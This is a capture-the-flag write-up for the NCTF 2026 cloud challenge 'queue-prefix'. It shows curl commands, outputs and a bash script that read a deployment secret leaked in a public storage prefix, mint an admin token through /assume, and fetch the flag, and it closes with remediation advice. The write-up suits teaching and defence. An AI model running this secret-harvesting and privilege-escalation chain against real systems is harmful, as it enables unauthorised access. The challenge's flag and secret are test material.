---
title: "NCTF 2026: queue-prefix (cloud role escalation)"
description: "A public prefix, a leaked credential, then a role escalation in S3-like storage."
date: 2026-11-30 12:40:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, cloud]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Cloud (hard, 423 pts) |
| **Flag** | `NCTF{f7cddca0992df30888bc633f}` |
| **Solved By** | **5KY11D01** |

---

![queue-prefix: overview](/assets/img/posts/nctf/nctf-queue-prefix-01-brief.svg){: .shadow .rounded-10 }


### queue-prefix write-up

The prompt reads: "Public prefix -> leaked credential -> role escalation. The flag for this instance is on the service filesystem." The service imitates an S3-style object store (a key-value store where each object has a path-like key, namespaced by prefix: `public/`, `private/`). The flag sits under `private/`, which an anonymous visitor cannot list, and the whole challenge is a two-flaw chain: a deployment secret left in the public prefix, then a role-minting route that trusts that secret.

> The instance URL below (`...t.ctf.tg`) is per-player and ephemeral; your own would differ.
{: .prompt-info }

#### Step 1: discover the API

```bash
curl -s https://pvklcxtrmkj3f4ym.t.ctf.tg/
```

```json
{"service":"queue-prefix object store","routes":["/list","/get","/assume"],"hint":"objects are namespaced by prefix (public/, private/)"}
```

Three routes: `/list`, `/get`, `/assume`. The flag is probably under `private/`.

#### Step 2: list the public prefix

```bash
curl -s "https://pvklcxtrmkj3f4ym.t.ctf.tg/list?prefix=public/"
```

```json
{"prefix":"public/","keys":["public/index.html","public/readme.txt","public/deploy_notes.txt"]}
```

`public/deploy_notes.txt` stands out: deployment notes often hold secrets left behind by developers. Listing `private/` confirms it is blocked for the anonymous role:

```json
{"error":"forbidden: role 'anonymous' cannot list prefix 'private/'"}
```

#### Step 3: read the file that leaks the secret

```bash
curl -s "https://pvklcxtrmkj3f4ym.t.ctf.tg/get?key=public/deploy_notes.txt"
```

```json
{"key":"public/deploy_notes.txt","value":"Deployment checklist:\n- rotate keys monthly\n- deploy_secret=s3cr3t_d3pl0y_9f2a1c (used by /assume to mint role tokens)\n- TODO: move this file out of public/ before launch\n"}
```

The file leaks `deploy_secret=s3cr3t_d3pl0y_9f2a1c` and even states that this secret is used by `/assume` to mint role tokens. The developer noted a TODO to move it out of `public/`, but forgot. That is the flaw.

#### Step 4: assume the admin role (escalation)

```bash
curl -s -X POST "https://pvklcxtrmkj3f4ym.t.ctf.tg/assume" \
  -H "Content-Type: application/json" \
  -d '{"deploy_secret":"s3cr3t_d3pl0y_9f2a1c","role":"admin"}'
```

```json
{"role":"admin","role_token":"eyJyb2xlIjoiYWRtaW4i...c0ffee...","expires_in":900}
```

We receive an admin `role_token` valid for 900 seconds.

#### Step 5-6: list and read the private flag with the token

```bash
curl -s "https://pvklcxtrmkj3f4ym.t.ctf.tg/list?prefix=private/" \
  -H "X-Role-Token: eyJyb2xlIjoiYWRtaW4i...c0ffee..."
# {"prefix":"private/","keys":["private/config.json","private/flag"]}

curl -s "https://pvklcxtrmkj3f4ym.t.ctf.tg/get?key=private/flag" \
  -H "X-Role-Token: eyJyb2xlIjoiYWRtaW4i...c0ffee..."
# {"key":"private/flag","value":"NCTF{f7cddca0992df30888bc633f}"}
```

**Flag:** `NCTF{f7cddca0992df30888bc633f}`

#### All-in-one script

```bash
#!/bin/bash
U="https://pvklcxtrmkj3f4ym.t.ctf.tg"   # <-- your instance

SECRET=$(curl -s "$U/get?key=public/deploy_notes.txt" \
  | grep -oE 'deploy_secret=[^ "]+' | cut -d= -f2)

TOKEN=$(curl -s -X POST "$U/assume" -H "Content-Type: application/json" \
  -d "{\"deploy_secret\":\"$SECRET\",\"role\":\"admin\"}" \
  | grep -oE '"role_token":"[^"]+"' | cut -d'"' -f4)

curl -s "$U/get?key=private/flag" -H "X-Role-Token: $TOKEN"; echo
```

#### The logic and the flaws

The service models an S3-style object store where `public/` is world-readable and `private/` is admin-only. Two flaws chain together. The first is **sensitive data exposure**: a deployment-notes file holding `deploy_secret` was left in `public/`, reachable with no authentication. The second is **broken access control plus privilege escalation**: `/assume` mints an admin token for anyone presenting that secret, with no further check (no user identity, no usage restriction). The secret should have lived server-side; instead it was publicly readable, which turns any anonymous visitor into an administrator. It is the classic cloud pattern: sensitive data forgotten in a "public" bucket.

#### How to fix every flaw

- **Never store a secret in a public zone.** Secrets belong in a dedicated secret manager (Vault, a cloud secrets manager, server environment variables), never in an object served to clients.
- **Classify and scan buckets.** Deny-by-default: everything is private unless explicitly marked public, and scan public content for sensitive patterns (`secret`, `password`, `token`, private keys).
- **Harden `/assume`.** A deployment secret must not mint admin tokens on demand. Granting a role should require strong authentication of the caller, be limited to specific identities (allow-list), and be logged and audited. Ideally the deployment secret is never exposed to a client and `/assume` is internal-only.
- **Least privilege.** The default (anonymous) role should read only what it strictly needs, and tokens should be short-lived (they already were, 900 s) and bound to a verified identity, so a stolen secret alone is not enough.


![queue-prefix: exploit run](/assets/img/posts/nctf/nctf-queue-prefix-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
